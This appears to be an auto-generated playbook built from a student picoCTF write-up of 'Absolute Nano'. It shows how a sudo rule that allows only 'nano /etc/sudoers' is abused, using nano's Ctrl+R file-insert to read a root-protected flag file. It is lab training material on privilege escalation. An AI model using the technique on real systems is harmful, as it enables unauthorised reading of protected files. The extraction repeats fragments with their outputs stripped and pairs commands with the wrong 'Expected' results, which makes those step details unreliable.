# Absolute Nano

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B74B7E95BB7BC5E7`
> Repository: La-Salle-Cyber-Security/PicoCTF-Writeups-2026-LSCSC
> Original path: General Skills/absolute_nano.md
> Source: https://github.com/La-Salle-Cyber-Security/PicoCTF-Writeups-2026-LSCSC/blob/d7983165cb1784b022a2faaf485b62fcc30280e2/General%20Skills/absolute_nano.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

You have complete power with nano. Think you can get the flag? The challenge provides SSH access to a system where the flag exists but cannot be read normally.

## Concept

After connecting to the server: The home directory contains a protected file: Attempting to read it fails: Output: Checking sudo permissions: Output: This means the user can run nano as root, but only on the file /etc/sudoers.

## Objective

Reproduce the documented solution for Absolute Nano and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Initial Analysis
- Initial Analysis (command 2)
- Initial Analysis (command 3)
- Exploit

## Tools

file

## Phases

### analysis: Initial Analysis

After connecting to the server: The home directory contains a protected file: Attempting to read it fails: Output: Checking sudo permissions: Output: This means the user can run nano as root, but only on the file /etc/sudoers.

```bash
ssh -p 57358 ctf-player@crystal-peak.picoctf.net
```

**Expected:** Permission denied
...
sudo -l
...
(ALL) NOPASSWD: /bin/nano /etc/sudoers

### analysis: Initial Analysis (command 2)

After connecting to the server: The home directory contains a protected file: Attempting to read it fails: Output: Checking sudo permissions: Output: This means the user can run nano as root, but only on the file /etc/sudoers.

```bash
ls
flag.txt
```

**Expected:** Permission denied
...
sudo -l
...
(ALL) NOPASSWD: /bin/nano /etc/sudoers

### analysis: Initial Analysis (command 3)

After connecting to the server: The home directory contains a protected file: Attempting to read it fails: Output: Checking sudo permissions: Output: This means the user can run nano as root, but only on the file /etc/sudoers.

```bash
cat flag.txt
```

**Expected:** Permission denied
...
sudo -l
...
(ALL) NOPASSWD: /bin/nano /etc/sudoers

### exploitation: Exploit

Open nano with sudo: Inside nano: Press: Nano will prompt for a file to read. Enter the path to the flag file: Nano inserts the contents of the file into the editor buffer, allowing the flag to be read.

```bash
sudo /bin/nano /etc/sudoers
```

**Expected:** Ctrl + R

### exploitation: Exploit (command 2)

Open nano with sudo: Inside nano: Press: Nano will prompt for a file to read. Enter the path to the flag file: Nano inserts the contents of the file into the editor buffer, allowing the flag to be read.

```bash
/home/ctf-player/flag.txt
```

**Expected:** Ctrl + R

## Lessons Learned

- Granting sudo access to editors is dangerous
- Editors can read arbitrary files once running as root
- File argument restrictions do not fully sandbox programs
- Many privilege escalation techniques rely on abusing allowed binaries

## Source

- Repository: `La-Salle-Cyber-Security/PicoCTF-Writeups-2026-LSCSC`
- Path: `General Skills/absolute_nano.md`
- Commit: `d7983165cb1784b022a2faaf485b62fcc30280e2`
- URL: https://github.com/La-Salle-Cyber-Security/PicoCTF-Writeups-2026-LSCSC/blob/d7983165cb1784b022a2faaf485b62fcc30280e2/General%20Skills/absolute_nano.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
